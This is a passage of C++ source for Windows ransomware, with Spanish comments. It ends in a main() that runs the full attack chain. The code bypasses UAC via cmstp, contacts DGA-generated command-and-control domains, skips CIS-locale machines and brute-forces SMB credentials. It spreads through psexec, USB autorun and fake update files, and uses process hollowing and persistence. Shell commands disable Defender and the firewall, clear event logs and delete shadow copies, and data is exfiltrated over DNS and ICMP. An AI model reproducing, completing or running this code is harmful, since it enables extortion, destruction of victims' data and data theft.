                << selfPath << "\"\":close\")";
            inf.close();
            
            std::string cmd = "cmstp.exe /s " + infPath;
            if (ShellExecuteA(NULL, "open", "cmstp.exe", cmd.c_str(), NULL, SW_HIDE)) {
                Sleep(1000);
                DeleteFileA(infPath.c_str());
                return true;
            }
            DeleteFileA(infPath.c_str());
        }
        return false;
    }

    static std::vector<std::string> generateDGADomains() {
        std::vector<std::string> domains;
        time_t now = time(0);
        tm* ltm = localtime(&now);
        std::random_device rd;
        std::mt19937 gen(rd() ^ now);
        
        std::string seed = std::to_string(ltm->tm_year + 1900) + 
                          std::to_string(ltm->tm_mon + 1) + 
                          std::to_string(ltm->tm_mday) + 
                          std::to_string(rd());
        
        unsigned long hash = 0;
        for (char c : seed) {
            hash = ((hash << 5) + hash) + c;
            hash ^= (hash >> 13);
        }
        
        for (int i = 0; i < 15; ++i) {
            std::string domain;
            hash ^= gen();
            unsigned long temp_hash = hash;
            
            for (int j = 0; j < 16; ++j) {
                temp_hash = ((temp_hash << 5) + temp_hash) + (temp_hash >> 27);
                domain += 'a' + (temp_hash % 26);
            }
            
            std::uniform_int_distribution<> tld_dis(0, 2);
            int tld = tld_dis(gen);
            
            if (tld == 0) domain += ".com";
            else if (tld == 1) domain += ".net";
            else domain += ".org";
            
            domains.push_back(domain);
        }
        
        domains.push_back("backupc2.onion");
        return domains;
    }

    static bool isCISCountry() {
        LCID lcid = GetSystemDefaultLCID();
        std::vector<LCID> cisLcids = {1049, 1059, 1058, 1087, 2115, 1091, 1068, 1079, 1063, 1062, 1066, 1092, 1098};
        
        for (const auto& cisLcid : cisLcids) {
            if (lcid == cisLcid) return true;
        }

        TIME_ZONE_INFORMATION tzInfo;
        if (GetTimeZoneInformation(&tzInfo) == TIME_ZONE_ID_INVALID) return false;
        
        std::wstring tzName = tzInfo.StandardName;
        std::vector<std::wstring> cisTimeZones = {
            L"Moscow Standard Time", L"Belarus Standard Time", L"Russian Standard Time",
            L"Ekaterinburg Standard Time", L"Volgograd Standard Time", L"Caucasus Standard Time",
            L"Georgia Standard Time"
        };
        
        for (const auto& cisTz : cisTimeZones) {
            if (tzName.find(cisTz) != std::wstring::npos) return true;
        }
        return false;
    }

    static std::string profileTarget() {
        std::string info;
        HRESULT hres = CoInitializeEx(0, COINIT_MULTITHREADED);
        
        if (SUCCEEDED(hres)) {
            IWbemLocator* pLoc = NULL;
            hres = CoCreateInstance(CLSID_WbemLocator, 0, CLSCTX_INPROC_SERVER, 
                                   IID_IWbemLocator, (LPVOID*)&pLoc);
            
            if (SUCCEEDED(hres)) {
                IWbemServices* pSvc = NULL;
                hres = pLoc->ConnectServer(_bstr_t(L"ROOT\\CIMV2"), NULL, NULL, 0, NULL, 0, 0, &pSvc);
                
                if (SUCCEEDED(hres)) {
                    IEnumWbemClassObject* pEnumerator = NULL;
                    hres = pSvc->ExecQuery(bstr_t("WQL"), bstr_t("SELECT * FROM Win32_ComputerSystem"), 
                                          WBEM_FLAG_FORWARD_ONLY | WBEM_FLAG_RETURN_IMMEDIATELY, 
                                          NULL, &pEnumerator);
                    
                    if (SUCCEEDED(hres)) {
                        IWbemClassObject* pclsObj = NULL;
                        ULONG uReturn = 0;
                        
                        while (pEnumerator) {
                            HRESULT hr = pEnumerator->Next(WBEM_INFINITE, 1, &pclsObj, &uReturn);
                            if (uReturn == 0) break;
                            
                            VARIANT vtProp;
                            hr = pclsObj->Get(L"Domain", 0, &vtProp, 0, 0);
                            
                            if (SUCCEEDED(hr)) {
                                info += "Domain: " + std::string(_bstr_t(vtProp.bstrVal)) + "\n";
                                VariantClear(&vtProp);
                            }
                            
                            hr = pclsObj->Get(L"UserName", 0, &vtProp, 0, 0);
                            if (SUCCEEDED(hr)) {
                                info += "User: " + std::string(_bstr_t(vtProp.bstrVal)) + "\n";
                                VariantClear(&vtProp);
                            }
                            pclsObj->Release();
                        }
                        pEnumerator->Release();
                    }
                    pSvc->Release();
                }
                pLoc->Release();
            }
            CoUninitialize();
        }
        return info;
    }

    static bool scanForVulnerabilities(const std::string& ip) {
        WSADATA wsaData;
        if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) return false;

        SOCKET sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
        if (sock == INVALID_SOCKET) {
            WSACleanup();
            return false;
        }

        sockaddr_in target;
        target.sin_family = AF_INET;
        target.sin_port = htons(445);
        inet_pton(AF_INET, ip.c_str(), &target.sin_addr);

        if (connect(sock, (sockaddr*)&target, sizeof(target)) == 0) {
            closesocket(sock);
            WSACleanup();
            return true;
        }

        closesocket(sock);
        WSACleanup();
        return false;
    }

    bool exploitModernVuln(const std::string& ip) {
        BYTE shellcode[] = {0x90};
        std::vector<BYTE> obfuscatedShellcode = polymorphicObfuscation(
            std::vector<BYTE>(shellcode, shellcode + sizeof(shellcode)));

        WSADATA wsaData;
        if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) return false;

        SOCKET sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
        if (sock == INVALID_SOCKET) {
            WSACleanup();
            return false;
        }

        sockaddr_in target;
        target.sin_family = AF_INET;
        target.sin_port = htons(445);
        inet_pton(AF_INET, ip.c_str(), &target.sin_addr);

        if (connect(sock, (sockaddr*)&target, sizeof(target)) != 0) {
            closesocket(sock);
            WSACleanup();
            return false;
        }

        if (send(sock, (char*)obfuscatedShellcode.data(), obfuscatedShellcode.size(), 0) <= 0) {
            closesocket(sock);
            WSACleanup();
            return false;
        }

        std::string remotePath = "\\\\" + ip + "\\C$\\Windows\\Temp\\malware_" + victimID + ".exe";
        if (CopyFileA(selfPath.c_str(), remotePath.c_str(), FALSE)) {
            std::string cmd = "psexec.exe \\\\" + ip + " -s " + remotePath;
            if (ShellExecuteA(NULL, "open", "psexec.exe", cmd.c_str(), NULL, SW_HIDE)) {
                closesocket(sock);
                WSACleanup();
                return true;
            }
        }

        closesocket(sock);
        WSACleanup();
        return false;
    }

    static bool isAdminShareAccessible(const std::string& ip) {
        NETRESOURCEA nr = {0};
        nr.dwType = RESOURCETYPE_DISK;
        nr.lpRemoteName = const_cast<char*>(("\\\\" + ip + "\\admin$").c_str());
        return WNetAddConnection2A(&nr, "", "", 0) == NO_ERROR;
    }

    bool autonomousSMBPropagation(const std::string& ip) {
        if (!isAdminShareAccessible(ip)) {
            return exploitModernVuln(ip);
        }

        std::string username, password;
        if (!bruteForceSMBCredentials(ip, username, password)) {
            return exploitModernVuln(ip);
        }

        NETRESOURCEA nr = {0};
        nr.dwType = RESOURCETYPE_DISK;
        nr.lpRemoteName = const_cast<char*>(("\\\\" + ip + "\\C$").c_str());
        
        DWORD res = WNetAddConnection2A(&nr, password.c_str(), username.c_str(), 0);
        if (res != NO_ERROR && res != ERROR_ALREADY_ASSIGNED) {
            return false;
        }

        std::string remotePath = "\\\\" + ip + "\\C$\\Windows\\Temp\\malware_" + victimID + ".exe";
        if (!CopyFileA(selfPath.c_str(), remotePath.c_str(), FALSE)) {
            WNetCancelConnection2A(nr.lpRemoteName, 0, TRUE);
            return false;
        }

        std::string cmd = "psexec.exe \\\\" + ip + " -s " + remotePath;
        if (ShellExecuteA(NULL, "open", "psexec.exe", cmd.c_str(), NULL, SW_HIDE)) {
            WNetCancelConnection2A(nr.lpRemoteName, 0, TRUE);
            return true;
        }

        WNetCancelConnection2A(nr.lpRemoteName, 0, TRUE);
        return false;
    }

    void usbPropagation() {
        std::vector<std::string> drives;
        DWORD drivesMask = GetLogicalDrives();
        
        for (int i = 0; i < 26; ++i) {
            if (drivesMask & (1 << i)) {
                char driveLetter[4];
                sprintf_s(driveLetter, "%c:", 'A' + i);
                
                DWORD driveType = GetDriveTypeA(driveLetter);
                if (driveType == DRIVE_REMOVABLE) {
                    drives.push_back(driveLetter);
                }
            }
        }

        for (const auto& drive : drives) {
            std::string targetPath = drive + "\\SystemUpdate_" + victimID + ".exe";
            if (CopyFileA(selfPath.c_str(), targetPath.c_str(), FALSE)) {
                std::string autorunPath = drive + "\\autorun.inf";
                std::ofstream autorun(autorunPath);
                
                if (autorun) {
                    autorun << "[AutoRun]\n";
                    autorun << "open=SystemUpdate_" << victimID << ".exe\n";
                    autorun << "action=Open System Update\n";
                    autorun.close();
                    
                    SetFileAttributesA(autorunPath.c_str(), FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
                    SetFileAttributesA(targetPath.c_str(), FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
                }
            }
        }
    }

    void propagateAsAppDownload() {
        std::vector<std::string> targetDirs = {
            "C:\\Users\\Public\\Downloads",
            "C:\\Users\\Public\\Desktop",
            "C:\\Temp"
        };
        
        std::vector<std::string> fakeNames = {
            "AdobeUpdate_" + victimID + ".exe",
            "WindowsPatch_" + victimID + ".exe",
            "CriticalUpdate_" + victimID + ".exe"
        };

        std::random_device rd;
        std::mt19937 gen(rd());
        std::uniform_int_distribution<> dis(0, fakeNames.size() - 1);

        for (const auto& dir : targetDirs) {
            std::string targetPath = dir + "\\" + fakeNames[dis(gen)];
            if (CopyFileA(selfPath.c_str(), targetPath.c_str(), FALSE)) {
                SetFileAttributesA(targetPath.c_str(), FILE_ATTRIBUTE_NORMAL);
            }
        }
    }

    static std::vector<std::string> scanNetwork() {
        std::vector<std::string> hosts;
        ULONG ulOutBufLen = sizeof(IP_ADAPTER_INFO);
        std::vector<BYTE> buffer(ulOutBufLen);
        PIP_ADAPTER_INFO pAdapterInfo = (IP_ADAPTER_INFO*)buffer.data();
        
        DWORD dwRetVal = GetAdaptersInfo(pAdapterInfo, &ulOutBufLen);
        
        if (dwRetVal == ERROR_BUFFER_OVERFLOW) {
            buffer.resize(ulOutBufLen);
            pAdapterInfo = (IP_ADAPTER_INFO*)buffer.data();
            dwRetVal = GetAdaptersInfo(pAdapterInfo, &ulOutBufLen);
        }

        if (dwRetVal == NO_ERROR) {
            PIP_ADAPTER_INFO pAdapter = pAdapterInfo;
            while (pAdapter) {
                IP_ADDR_STRING* pIpAddr = &pAdapter->IpAddressList;
                while (pIpAddr) {
                    std::string ip = pIpAddr->IpAddress.String;
                    size_t lastDot = ip.find_last_of('.');
                    if (lastDot != std::string::npos) {
                        std::string subnet = ip.substr(0, lastDot);
                        for (int i = 1; i <= 254; ++i) {
                            hosts.push_back(subnet + "." + std::to_string(i));
                        }
                    }
                    pIpAddr = pIpAddr->Next;
                }
                pAdapter = pAdapter->Next;
            }
        }
        return hosts;
    }

    static bool bruteForceSMBCredentials(const std::string& ip, std::string& username, std::string& password) {
        std::vector<std::string> usernames = {"Administrator", "Admin", "Guest", "user", "root", "test"};
        std::vector<std::string> passwords = {"password", "admin123", "", "123456", "P@ssw0rd", "admin", 
                                             "letmein", "1234", "qwerty", "password1", "welcome", "abc123", 
                                             "1q2w3e4r", "adminadmin", "passw0rd"};

        for (const auto& user : usernames) {
            for (const auto& pass : passwords) {
                NETRESOURCEA nr = {0};
                nr.dwType = RESOURCETYPE_DISK;
                nr.lpRemoteName = const_cast<char*>(("\\\\" + ip + "\\C$").c_str());
                
                DWORD res = WNetAddConnection2A(&nr, pass.c_str(), user.c_str(), 0);
                if (res == NO_ERROR || res == ERROR_ALREADY_ASSIGNED) {
                    username = user;
                    password = pass;
                    WNetCancelConnection2A(nr.lpRemoteName, 0, TRUE);
                    return true;
                }
                Sleep(200);
            }
        }
        return false;
    }

    void processHollowing(const std::string& targetExe) {
        STARTUPINFOA si = { sizeof(si) };
        PROCESS_INFORMATION pi;
        
        if (CreateProcessA(targetExe.c_str(), NULL, NULL, NULL, FALSE, CREATE_SUSPENDED, NULL, NULL, &si, &pi)) {
            std::ifstream selfFile(selfPath, std::ios::binary);
            if (!selfFile) {
                CloseHandle(pi.hProcess);
                CloseHandle(pi.hThread);
                return;
            }
            
            std::vector<char> buffer((std::istreambuf_iterator<char>(selfFile)), {});
            selfFile.close();

            std::vector<BYTE> obfuscated = polymorphicObfuscation(
                std::vector<BYTE>(buffer.begin(), buffer.end()));
            
            LPVOID remoteMem = VirtualAllocEx(pi.hProcess, NULL, obfuscated.size(), 
                                             MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
            
            if (remoteMem) {
                if (WriteProcessMemory(pi.hProcess, remoteMem, obfuscated.data(), 
                                      obfuscated.size(), NULL)) {
                    CONTEXT ctx = {0};
                    ctx.ContextFlags = CONTEXT_FULL;
                    
                    if (GetThreadContext(pi.hThread, &ctx)) {
                        ctx.Rip = (DWORD64)remoteMem;
                        
                        std::vector<BYTE> fakeStack(0x1000, 0);
                        LPVOID fakeStackMem = VirtualAllocEx(pi.hProcess, NULL, fakeStack.size(), 
                                                           MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
                        
                        if (fakeStackMem) {
                            WriteProcessMemory(pi.hProcess, fakeStackMem, fakeStack.data(), 
                                              fakeStack.size(), NULL);
                            ctx.Rsp = (DWORD64)fakeStackMem + fakeStack.size();
                            SetThreadContext(pi.hThread, &ctx);
                            ResumeThread(pi.hThread);
                            VirtualFreeEx(pi.hProcess, fakeStackMem, 0, MEM_RELEASE);
                        }
                    }
                }
                VirtualFreeEx(pi.hProcess, remoteMem, 0, MEM_RELEASE);
            }
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        }
    }

    void ensureRobustPersistence() {
        if (!isAdmin()) {
            if (!uacBypass()) {
                return;
            }
        }

        HKEY hKey;
        if (RegOpenKeyExA(HKEY_CURRENT_USER, "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 
                         0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
            RegSetValueExA(hKey, "SystemUpdate", 0, REG_SZ, 
                          (BYTE*)selfPath.c_str(), selfPath.size() + 1);
            RegCloseKey(hKey);
        }

        if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 
                         0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
            RegSetValueExA(hKey, "SystemUpdateLM", 0, REG_SZ, 
                          (BYTE*)selfPath.c_str(), selfPath.size() + 1);
            RegCloseKey(hKey);
        }

        HRESULT hr = CoInitialize(NULL);
        if (SUCCEEDED(hr)) {
            ITaskService* pService = NULL;
            hr = CoCreateInstance(CLSID_TaskScheduler, NULL, CLSCTX_INPROC_SERVER, 
                                 IID_ITaskService, (void**)&pService);
            
            if (SUCCEEDED(hr)) {
                hr = pService->Connect(_variant_t(), _variant_t(), _variant_t(), _variant_t());
                
                if (SUCCEEDED(hr)) {
                    ITaskFolder* pRootFolder = NULL;
                    hr = pService->GetFolder(_bstr_t(L"\\"), &pRootFolder);
                    
                    if (SUCCEEDED(hr)) {
                        ITaskDefinition* pTask = NULL;
                        hr = pService->NewTask(0, &pTask);
                        
                        if (SUCCEEDED(hr)) {
                            ITriggerCollection* pTriggerCollection = NULL;
                            hr = pTask->get_Triggers(&pTriggerCollection);
                            
                            if (SUCCEEDED(hr)) {
                                ITrigger* pTrigger = NULL;
                                hr = pTriggerCollection->Create(TASK_TRIGGER_BOOT, &pTrigger);
                                
                                if (SUCCEEDED(hr)) {
                                    IActionCollection* pActionCollection = NULL;
                                    hr = pTask->get_Actions(&pActionCollection);
                                    
                                    if (SUCCEEDED(hr)) {
                                        IAction* pAction = NULL;
                                        hr = pActionCollection->Create(TASK_ACTION_EXEC, &pAction);
                                        
                                        if (SUCCEEDED(hr)) {
                                            IExecAction* pExecAction = NULL;
                                            hr = pAction->QueryInterface(IID_IExecAction, (void**)&pExecAction);
                                            
                                            if (SUCCEEDED(hr)) {
                                                pExecAction->put_Path(_bstr_t(selfPath.c_str()));
                                                IRegisteredTask* pRegisteredTask = NULL;
                                                
                                                hr = pRootFolder->RegisterTaskDefinition(
                                                    _bstr_t(L"SystemUpdateTask"), pTask, 
                                                    TASK_CREATE_OR_UPDATE, _variant_t(), _variant_t(), 
                                                    TASK_LOGON_INTERACTIVE_TOKEN, _variant_t(L""), 
                                                    &pRegisteredTask);
                                                
                                                if (SUCCEEDED(hr) && pRegisteredTask) {
                                                    pRegisteredTask->Release();
                                                }
                                                pExecAction->Release();
                                            }
                                            pAction->Release();
                                        }
                                        pActionCollection->Release();
                                    }
                                    pTrigger->Release();
                                }
                                pTriggerCollection->Release();
                            }
                            pTask->Release();
                        }
                        pRootFolder->Release();
                    }
                    pService->Release();
                }
            }
            CoUninitialize();
        }

        std::string startupPath = "C:\\Users\\Public\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\update.lnk";
        hr = CoInitialize(NULL);
        
        if (SUCCEEDED(hr)) {
            IShellLinkA* psl = NULL;
            hr = CoCreateInstance(CLSID_ShellLink, NULL, CLSCTX_INPROC_SERVER, 
                                 IID_IShellLinkA, (LPVOID*)&psl);
            
            if (SUCCEEDED(hr)) {
                psl->SetPath(selfPath.c_str());
                IPersistFile* ppf = NULL;
                hr = psl->QueryInterface(IID_IPersistFile, (void**)&ppf);
                
                if (SUCCEEDED(hr)) {
                    std::wstring wStartupPath(startupPath.begin(), startupPath.end());
                    ppf->Save(wStartupPath.c_str(), TRUE);
                    ppf->Release();
                }
                psl->Release();
            }
            CoUninitialize();
        }
    }

    static std::string base64Encode(const std::string& input) {
        const std::string base64_chars = 
            "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        
        std::string encoded;
        int i = 0;
        unsigned char char_array_3[3];
        unsigned char char_array_4[4];

        for (char c : input) {
            char_array_3[i++] = c;
            if (i == 3) {
                char_array_4[0] = (char_array_3[0] & 0xfc) >> 2;
                char_array_4[1] = ((char_array_3[0] & 0x03) << 4) + ((char_array_3[1] & 0xf0) >> 4);
                char_array_4[2] = ((char_array_3[1] & 0x0f) << 2) + ((char_array_3[2] & 0xc0) >> 6);
                char_array_4[3] = char_array_3[2] & 0x3f;

                for (int k = 0; k < 4; k++) {
                    encoded += base64_chars[char_array_4[k]];
                }
                i = 0;
            }
        }

        if (i) {
            for (int k = i; k < 3; k++) {
                char_array_3[k] = '\0';
            }

            char_array_4[0] = (char_array_3[0] & 0xfc) >> 2;
            char_array_4[1] = ((char_array_3[0] & 0x03) << 4) + ((char_array_3[1] & 0xf0) >> 4);
            char_array_4[2] = ((char_array_3[1] & 0x0f) << 2) + ((char_array_3[2] & 0xc0) >> 6);

            for (int k = 0; k < i + 1; k++) {
                encoded += base64_chars[char_array_4[k]];
            }

            while (i++ < 3) {
                encoded += '=';
            }
        }
        return encoded;
    }

    void dnsTunnelingExfil(const std::string& data) {
        std::string encoded = base64Encode(data);
        std::vector<std::thread> threads;
        
        for (size_t i = 0; i < encoded.size(); i += 32) {
            std::string chunk = encoded.substr(i, std::min<size_t>(32, encoded.size() - i));
            threads.push_back(std::thread([chunk, this]() {
                std::string query = std::to_string(std::hash<std::string>{}(chunk)) + "." + generateDGADomains()[0];
                
                WSADATA wsaData;
                if (WSAStartup(MAKEWORD(2, 2), &wsaData) == 0) {
                    struct hostent* host = gethostbyname(query.c_str());
                    if (host) {
                        // Query enviada
                    }
                    WSACleanup();
                }
            }));
            Sleep(50);
        }
        
        for (auto& t : threads) {
            if (t.joinable()) t.join();
        }
    }

    bool icmpExfiltration(const std::string& data) {
        WSADATA wsaData;
        if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) return false;

        SOCKET sock = socket(AF_INET, SOCK_RAW, IPPROTO_ICMP);
        if (sock == INVALID_SOCKET) {
            WSACleanup();
            return false;
        }

        sockaddr_in dest;
        dest.sin_family = AF_INET;
        dest.sin_port = htons(0);
        inet_pton(AF_INET, "8.8.8.8", &dest.sin_addr);

        struct {
            BYTE type;
            BYTE code;
            USHORT checksum;
            USHORT id;
            USHORT seq;
            char data[32];
        } icmp_packet;

        icmp_packet.type = 8;
        icmp_packet.code = 0;
        icmp_packet.id = GetCurrentProcessId();
        icmp_packet.seq = 1;

        std::string encoded = base64Encode(data);
        
        for (size_t i = 0; i < encoded.size(); i += 32) {
            std::string chunk = encoded.substr(i, std::min<size_t>(32, encoded.size() - i));
            memcpy(icmp_packet.data, chunk.c_str(), chunk.size());
            
            icmp_packet.checksum = 0;
            USHORT* packet = (USHORT*)&icmp_packet;
            unsigned long sum = 0;
            
            for (int j = 0; j < sizeof(icmp_packet) / 2; ++j) {
                sum += packet[j];
            }
            
            sum = (sum >> 16) + (sum & 0xFFFF);
            sum += (sum >> 16);
            icmp_packet.checksum = ~sum;

            if (sendto(sock, (char*)&icmp_packet, sizeof(icmp_packet), 0, 
                      (sockaddr*)&dest, sizeof(dest)) <= 0) {
                closesocket(sock);
                WSACleanup();
                return false;
            }
            Sleep(50);
        }

        closesocket(sock);
        WSACleanup();
        return true;
    }

    bool exfiltrateData(const std::string& data) {
        std::string encryptedData = encryptAESKeyWithRSA(data);
        if (encryptedData.empty()) return false;

        if (icmpExfiltration(encryptedData)) return true;
        dnsTunnelingExfil(encryptedData);
        return true;
    }

    bool checkForUpdates() {
        HINTERNET hSession = WinHttpOpen(L"SystemUpdate", 
                                        WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, 
                                        WINHTTP_NO_PROXY_NAME, 
                                        WINHTTP_NO_PROXY_BYPASS, 0);
        if (!hSession) return false;

        auto domains = generateDGADomains();
        bool success = false;
        
        for (const auto& domain : domains) {
            std::wstring wDomain(domain.begin(), domain.end());
            HINTERNET hConnect = WinHttpConnect(hSession, wDomain.c_str(), 
                                              INTERNET_DEFAULT_HTTPS_PORT, 0);
            
            if (hConnect) {
                HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", L"/update", 
                                                      NULL, WINHTTP_NO_REFERER, 
                                                      WINHTTP_DEFAULT_ACCEPT_TYPES, 
                                                      WINHTTP_FLAG_SECURE);
                
                if (hRequest) {
                    if (WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, 
                                         WINHTTP_NO_REQUEST_DATA, 0, 0, 0)) {
                        if (WinHttpReceiveResponse(hRequest, NULL)) {
                            success = true;
                        }
                    }
                    WinHttpCloseHandle(hRequest);
                }
                WinHttpCloseHandle(hConnect);
            }
            if (success) break;
            Sleep(1000);
        }
        
        WinHttpCloseHandle(hSession);
        return success;
    }

    void disableSecurityServices() {
        if (!isAdmin()) return;

        system("net stop WinDefend >nul 2>&1");
        system("sc config WinDefend start= disabled >nul 2>&1");
        system("net stop wscsvc >nul 2>&1");
        system("sc config wscsvc start= disabled >nul 2>&1");
        system("net stop wuauserv >nul 2>&1");
        system("sc config wuauserv start= disabled >nul 2>&1");
        system("netsh advfirewall set allprofiles state off >nul 2>&1");
    }

    void advancedAntiForensic() {
        if (!isAdmin()) return;

        HANDLE hToken;
        if (OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken)) {
            TOKEN_PRIVILEGES tp;
            LookupPrivilegeValue(NULL, SE_BACKUP_NAME, &tp.Privileges[0].Luid);
            tp.PrivilegeCount = 1;
            tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
            AdjustTokenPrivileges(hToken, FALSE, &tp, 0, NULL, NULL);
            CloseHandle(hToken);
        }

        system("wevtutil cl Security >nul 2>&1");
        system("wevtutil cl System >nul 2>&1");
        system("wevtutil cl Application >nul 2>&1");
        system("vssadmin delete shadows /all /quiet >nul 2>&1");
        system("cipher /w:C:\\ >nul 2>&1");
        system("reg add \"HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows NT\\SystemRestore\" /v DisableSR /t REG_DWORD /d 1 /f >nul 2>&1");
        system("del /s /q %TEMP%\\* >nul 2>&1");
        system("del /s /q C:\\Windows\\Prefetch\\* >nul 2>&1");

        HANDLE hFile = CreateFileA(selfPath.c_str(), FILE_WRITE_ATTRIBUTES, FILE_SHARE_READ, 
                                  NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
        
        if (hFile != INVALID_HANDLE_VALUE) {
            FILETIME ft;
            SYSTEMTIME st;
            GetSystemTime(&st);
            st.wYear -= 5;
            SystemTimeToFileTime(&st, &ft);
            SetFileTime(hFile, &ft, &ft, &ft);
            CloseHandle(hFile);
        }

        SetPriorityClass(GetCurrentProcess(), PROCESS_MODE_BACKGROUND_BEGIN);
    }

    void selfDestruct() {
        if (!isAdmin()) return;

        HANDLE hFile = CreateFileA(selfPath.c_str(), GENERIC_WRITE, 0, NULL, 
                                  OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
        
        if (hFile != INVALID_HANDLE_VALUE) {
            std::vector<char> garbage(1024, 0);
            std::random_device rd;
            std::mt19937 gen(rd());
            std::uniform_int_distribution<> dis(0, 255);
            
            for (auto& byte : garbage) {
                byte = dis(gen);
            }
            
            DWORD bytesWritten;
            for (size_t i = 0; i < 10; ++i) {
                SetFilePointer(hFile, 0, NULL, FILE_BEGIN);
                WriteFile(hFile, garbage.data(), garbage.size(), &bytesWritten, NULL);
            }
            CloseHandle(hFile);
        }

        std::string batchPath = "C:\\Temp\\selfdestruct_" + generateVictimID() + ".bat";
        std::ofstream batch(batchPath);
        
        if (batch) {
            batch << "@echo off\n";
            batch << ":repeat\n";
            batch << "del \"" << selfPath << "\"\n";
            batch << "if exist \"" << selfPath << "\" goto repeat\n";
            batch << "del \"%~f0\"\n";
            batch.close();
            
            std::string cmd = "cmd.exe /C \"" + batchPath + "\"";
            ShellExecuteA(NULL, "open", "cmd.exe", cmd.c_str(), NULL, SW_HIDE);
        }

        HKEY hKey;
        if (RegOpenKeyExA(HKEY_CURRENT_USER, "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 
                         0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
            RegDeleteValueA(hKey, "SystemUpdate");
            RegCloseKey(hKey);
        }

        HRESULT hr = CoInitialize(NULL);
        if (SUCCEEDED(hr)) {
            ITaskService* pService = NULL;
            hr = CoCreateInstance(CLSID_TaskScheduler, NULL, CLSCTX_INPROC_SERVER, 
                                 IID_ITaskService, (void**)&pService);
            
            if (SUCCEEDED(hr)) {
                hr = pService->Connect(_variant_t(), _variant_t(), _variant_t(), _variant_t());
                
                if (SUCCEEDED(hr)) {
                    ITaskFolder* pRootFolder = NULL;
                    hr = pService->GetFolder(_bstr_t(L"\\"), &pRootFolder);
                    
                    if (SUCCEEDED(hr)) {
                        pRootFolder->DeleteTask(_bstr_t(L"SystemUpdateTask"), 0);
                        pRootFolder->Release();
                    }
                    pService->Release();
                }
            }
            CoUninitialize();
        }
    }

    static DWORD GetAVProcessPID() {
        std::vector<std::string> avProcesses = {"MsMpEng.exe", "avp.exe", "Mcshield.exe", 
                                               "avgnt.exe", "bdagent.exe", "egui.exe"};
        
        HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        DWORD pid = 0;
        
        if (hSnap != INVALID_HANDLE_VALUE) {
            PROCESSENTRY32 pe = { sizeof(pe) };
            if (Process32First(hSnap, &pe)) {
                do {
                    for (const auto& av : avProcesses) {
                        if (_stricmp(pe.szExeFile, av.c_str()) == 0) {
                            pid = pe.th32ProcessID;
                            break;
                        }
                    }
                } while (Process32Next(hSnap, &pe) && pid == 0);
            }
            CloseHandle(hSnap);
        }
        return pid;
    }

public:
    Ransomware() {
        victimID = generateVictimID();
        char tempPath[MAX_PATH];
        GetModuleFileNameA(NULL, tempPath, MAX_PATH);
        selfPath = tempPath;
        aesKey = generateAESKey();
        std::vector<BYTE> publicKey(rsaPublicKey, rsaPublicKey + rsaPublicKeySize);
        rsaHandler.importPublicKey(publicKey);
    }

    void execute() {
        if (detectAnalysisEnvironment()) {
            return;
        }

        if (isCISCountry()) {
            return;
        }

        if (!isAdmin() && !uacBypass()) {
            if (!attemptPrivilegeEscalation()) {
                // Continúa sin privilegios
            }
        }

        disableSecurityServices();
        advancedAVEvasion();
        advancedAntiForensic();
        logDecryptionAttempts();

        std::string targetInfo = profileTarget();
        exfiltrateData(targetInfo);

        if (aesKey.empty()) {
            MessageBoxA(NULL, "Failed to generate AES key.", "Error", MB_OK | MB_ICONERROR);
            return;
        }

        // Cifrar archivos en directorios clave
        std::vector<std::string> targetDirs = {"C:\\Users", "C:\\Documents", "D:\\"};
        for (const auto& dir : targetDirs) {
            encryptFilesInDirectory(dir);
        }

        // Generar nota de rescate
        generateRansomNote("C:\\");

        // Persistencia y propagación
        ensureRobustPersistence();
        usbPropagation();
        propagateAsAppDownload();

        // Propagación en red
        std::vector<std::string> networkHosts = scanNetwork();
        for (const auto& host : networkHosts) {
            autonomousSMBPropagation(host);
        }

        // Auto-destrucción después de un tiempo
        Sleep(60000); // Esperar 1 minuto
        selfDestruct();
    }
};

int main() {
    try {
        Ransomware ransomware;
        ransomware.execute();
    } catch (const std::exception& e) {
        MessageBoxA(NULL, e.what().c_str(), "Ransomware Error", MB_OK | MB_ICONERROR);
    }
    return 0;
}